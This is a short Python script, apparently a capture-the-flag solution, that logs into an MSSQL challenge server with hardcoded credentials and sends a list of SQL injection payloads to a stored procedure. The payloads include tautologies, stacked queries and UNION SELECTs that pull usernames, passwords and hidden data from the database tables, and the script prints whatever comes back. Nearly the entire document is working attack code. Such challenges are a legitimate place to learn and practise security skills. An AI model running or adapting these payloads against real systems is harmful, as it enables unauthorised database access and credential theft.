#!/usr/bin/env python3
import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10374
USER = "worker"
PASSWORD = "NorthSec2023!"


PAYLOADS = [
    "worker",
    "admin",
    "administrator",
    "god",
    "GOD",
    "mbergeron",
    "'",
    "worker'",
    "worker'--",
    "' OR 1=1--",
    "' OR '1'='1",
    "x' OR 1=1--",
    "x'; SELECT @@version--",
    "x' UNION SELECT 'UNION_OK'--",
    "x' UNION ALL SELECT username FROM dbo.Accounts--",
    "x' UNION ALL SELECT password FROM dbo.Accounts--",
    "x' UNION ALL SELECT username+':' + password FROM dbo.Accounts--",
    "x' UNION ALL SELECT CONVERT(varchar(max), data, 1) FROM dbo.Gibberish--",
    "x' UNION ALL SELECT CAST(data AS varchar(max)) FROM dbo.Gibberish--",
]


def run(cur, payload):
    sql = "EXEC god.dbo.GetWorkerProperty @workername=%s"
    print(f"\n=== payload {payload!r} ===")
    try:
        cur.execute(sql, (payload,))
        while True:
            if cur.description:
                print("columns:", [d[0] for d in cur.description])
                for row in cur.fetchall():
                    print(row)
            if not cur.nextset():
                break
    except Exception as e:
        print(f"ERROR {type(e).__name__}: {e}")


def main():
    conn = pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        as_dict=True,
    )
    cur = conn.cursor()
    for payload in PAYLOADS:
        run(cur, payload)
    conn.close()


if __name__ == "__main__":
    main()
